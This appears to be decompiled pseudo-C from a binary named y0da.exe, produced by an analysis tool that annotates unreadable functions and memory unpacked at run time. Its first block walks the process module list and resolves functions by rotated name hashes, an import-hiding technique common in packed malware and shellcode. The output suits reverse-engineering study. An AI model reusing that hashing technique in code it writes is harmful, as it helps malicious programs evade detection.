  (*(code *)(__int64)(v256 + (unsigned __int64)(unsigned int)*v268))(0, 0, 0, 0, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v270 = *(__int64 *)frame.f_70;
  frame.f_0 = v269;
  sub_180050caf(v270);
  v271 = (void **)SECOND_GIVEN();
  v272 = *(void **)((__int64)v271[3] + 0x20);
  while (true) {
    v273 = part1_FUN_18003cede(v272,&v274,&v275);
    v276 = *(_DWORD *)(v275 + 60);
    if (*(_WORD *)(v275 + (unsigned __int64)v276 + 24) == 523) {
      v277 = *(_DWORD *)(v275 + (unsigned __int64)v276 + 136);
      if (v277 != 0) {
        v278 = v275 + v277;
        v279 = (int *)(v278 + 24);
        v280 = (int *)(v278 + 32);
        v281 = (unsigned int)*v280;
        v282 = (unsigned int)*v279;
        while (v282 != 0) {
          v283 = part2_FUN_18003cede(v275, v282, v281);
          v282--;
          if ((((unsigned int)v283 << 24 | (unsigned int)v283 >> 8) << 27 | ((unsigned int)v283 << 24 | (unsigned int)v283 >> 8) >> 5) + ((((unsigned int)v273 << 22 | (unsigned int)v273 >> 10) << 29 | ((unsigned int)v273 << 22 | (unsigned int)v273 >> 10) >> 3) + (unsigned int)v274) == -0x1ec4138c) {
            goto LAB_180044870_263;
          }
        }
      }
    }
    v272 = v272->f_0;
  }
LAB_180044870_263:
  UNRECOVERED();
}

// function at 0x445ad, read from the machine it runs on

void sub_1800445ad(void)
{

  sub_18001b9d7();
  return;
}

// function at 0x4f60e, read from the machine it runs on

void sub_18004f60e(void)
{

  sub_18001ae91();
  return;
}

// function at 0x50caf, read from the machine it runs on

void sub_180050caf(_QWORD a1)
{

  // no call of it is known and it sets rdx before it returns: a second value it may give back is not written
  sub_1800416a6(a1);
  return;
}

// function at 0x548f, read from the machine it runs on

void sub_18000548f(void)
{

  sub_18004db3c();
  return;
}

// function at 0xea83, read from the machine it runs on

void sub_18000ea83(void)
{

  // it reads places of its stack before anything is put there, and what it does depends on what was in them: they hold 0 here
  *(int *)0 = 0;
  sub_180012a23();
  return;
}

// function at 0x12a23, read from the machine it runs on

void sub_180012a23(void)
{

  return;
}

// function at 0x1ae91, read from the machine it runs on

void sub_18001ae91(void)
{

  sub_18000ea83();
  return;
}

// function at 0x1b9d7, read from the machine it runs on

void sub_18001b9d7(void)
{

  sub_18000548f();
  return;
}

// function at 0x21fba, read from the machine it runs on

void sub_180021fba(void)
{

  return;
}

// function at 0x3cd09, read from the machine it runs on

void sub_18003cd09(_QWORD a1, int a2)
{

  // no call of it is known and it sets rdx before it returns: a second value it may give back is not written
  sub_1800646c2();
  GIVE_SECOND(__readgsqword(a2));
  return;
}

// function at 0x416a6, read from the machine it runs on

void sub_1800416a6(_QWORD a1)
{

  // no call of it is known and it sets rdx before it returns: a second value it may give back is not written
  sub_18003cd09(a1, 96);
  return;
}

// function at 0x4db3c, read from the machine it runs on

void sub_18004db3c(void)
{

  // it reads places of its stack before anything is put there, and what it does depends on what was in them: they hold 0 here
  sub_1800522a9();
  return;
}

// function at 0x522a9, read from the machine it runs on

void sub_1800522a9(void)
{

  return;
}

// function at 0x646c2, read from the machine it runs on

void sub_1800646c2(void)
{

  return;
}

// machine code of y0da.exe: 17 written of 19
//   not written: sub_14d24: it goes where nobody can say, at 0x6080b; code nobody can read, at 0x2fbdc; it depends on a register nobody gives it
//   not written: sub_26aea: code nobody can read, at 0x1adea; it does not give back a register of its caller
// code in memory of no module (allocated, unpacked or generated while it ran): 0 written of 1
//   not written: region 0x7ffc12320000, 2 blocks ran: not part of this answer (ProtoPseudo <recording> --module memory:0x7ffc12320000)
// other modules where code ran: 0 written of 12
//   not written: 12 modules of Windows: they are not the program: not read
